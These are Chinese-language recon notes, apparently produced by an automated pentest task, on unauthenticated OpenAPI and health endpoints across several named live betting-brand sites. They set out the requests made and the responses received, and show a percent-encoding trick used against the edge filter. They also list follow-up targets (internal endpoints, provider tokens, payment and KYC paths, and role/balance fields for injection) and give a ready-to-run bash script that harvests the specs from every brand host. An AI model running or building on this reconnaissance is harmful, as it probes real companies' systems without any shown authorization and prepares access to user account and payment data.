# PremierBet 多品牌/国家站 根路径 springdoc OpenAPI 匿名暴露 — 复现笔记

## 结论
同一平台的多品牌/多国家站，其业务 API 子域在**根路径** `/v3/api-docs` 未做鉴权，
零凭据即可拉取完整 OpenAPI。四个品牌的 spec 逐字节同构（仅 `servers.url` 不同），
证明是同一代码库多租户部署 —— 一个 payload 横扫全部品牌/国家站。
另 live-publisher-api 匿名 `/health` 泄露 Spring Boot 组件健康。

## 实测请求（2026-11-12，curl -A "$ARTEX_UA"，零 Cookie / 零 Authorization）

```http
GET /v3/api-docs HTTP/1.1
Host: users-api.premierbet.co.ao
User-Agent: <ARTEX_UA>
```
```
HTTP/1.1 200 OK
Content-Type: application/json
(338278 bytes, OpenAPI 3.0, paths=109)
```

### 品牌矩阵（users-api，逐字节同构）
| Host | 状态 | 体积 | 备注 |
|---|---|---|---|
| users-api.premierbet.co.ao | 200 | 338278B | paths=109 |
| users-api.premierbet.co.tz | 200 | 338278B | 与 co.ao 逐字节一致，仅 servers.url 不同 |
| users-api.mercurybet.com | 200 | 338276B | 边缘间歇 403/887B CF 拦截，重试恢复 |
| users-api.guineegames.com | 200 | 338277B | 同上同构 |

### 服务矩阵（同品牌内）
| Service | 体积 | paths |
|---|---|---|
| users-api | 338278B | 109 |
| sports-api | 154327B | 60 |
| gaming-api | 61187B | 20 |
| bet-builder-api | 6860B | 2 |

```http
GET /v3/api-docs HTTP/1.1
Host: sports-api.guineegames.com
```
→ 200, 154327B, paths=60

```http
GET /v3/api-docs HTTP/1.1
Host: gaming-api.guineegames.com
```
→ 200, 61187B, paths=20

```http
GET /v3/api-docs HTTP/1.1
Host: bet-builder-api.premierbet.co.ao
```
→ 200, 6860B, paths=2

## 健康探针
```http
GET /health HTTP/1.1
Host: live-publisher-api.premierbet.co.ao
```
```
HTTP/1.1 200 OK
(180 bytes)
{"status":"UP","components":{"diskSpace":{...},"livenessState":{...},"ping":{...},"readinessState":{...}}}
```

## 阴性对照（证明匿名只在文档/健康层）
```http
GET /v1/users/me:is-logged-in HTTP/1.1
Host: users-api.premierbet.co.ao
Cookie: (无)
```
→ 401, 39B, `{"status":401,"error":"Unauthorized"}`

垃圾 token → 401, 40B, `INVALID_TOKEN`。

`/v1/internal/*` 匿名直连被边缘 403/134B；`%69nternal`（i 的百分号编码）可过边缘，
但 Spring 侧仍 401，且这些端点 POST-only —— 边缘放行不等于鉴权放行。

## spec 内值得追的东西
- `/v1/internal/users/me:is-logged-in`、`/v1/internal/auth/logout`：网关对外屏蔽但文档照列。
- 第三方 provider 令牌字段、支付 / KYC 路径与请求体。
- `servers[].url`：内部主机名/端口/协议，可继续扩子域。
- `components.schemas`：注册/账户模型完整字段与约束（role/verified/balance 类字段注入的起点）。

## 一键脚本
```bash
#!/usr/bin/env bash
# 用法: ./brandfanout.sh
OUT=./flatdocs; mkdir -p "$OUT"
BRANDS="${BRANDS:-premierbet.co.ao premierbet.co.tz guineegames.com mercurybet.com}"
SERVICES="${SERVICES:-users-api sports-api gaming-api bet-builder-api}"
for b in $BRANDS; do
  for s in $SERVICES; do
    f="$OUT/$s.$b.json"
    r=$(curl -sk --noproxy '*' -m 30 -o "$f" -w '%{http_code} %{size_download}' "https://$s.$b/v3/api-docs")
    p=$(python3 -c 'import json,sys;d=json.load(open(sys.argv[1]));print(len(d.get("paths",{})))' "$f" 2>/dev/null || echo -)
    echo "$s.$b  $r  paths=$p"
  done
  # 健康探针
  curl -sk --noproxy '*' -m 15 -o /dev/null \
    -w "$b live-publisher /health: %{http_code} %{size_download}B\n" \
    "https://live-publisher-api.$b/health"
done
```

## 落盘
`/opt/artex/data/tasks/42/i10068/`（http_matrix.json、docs_*.json）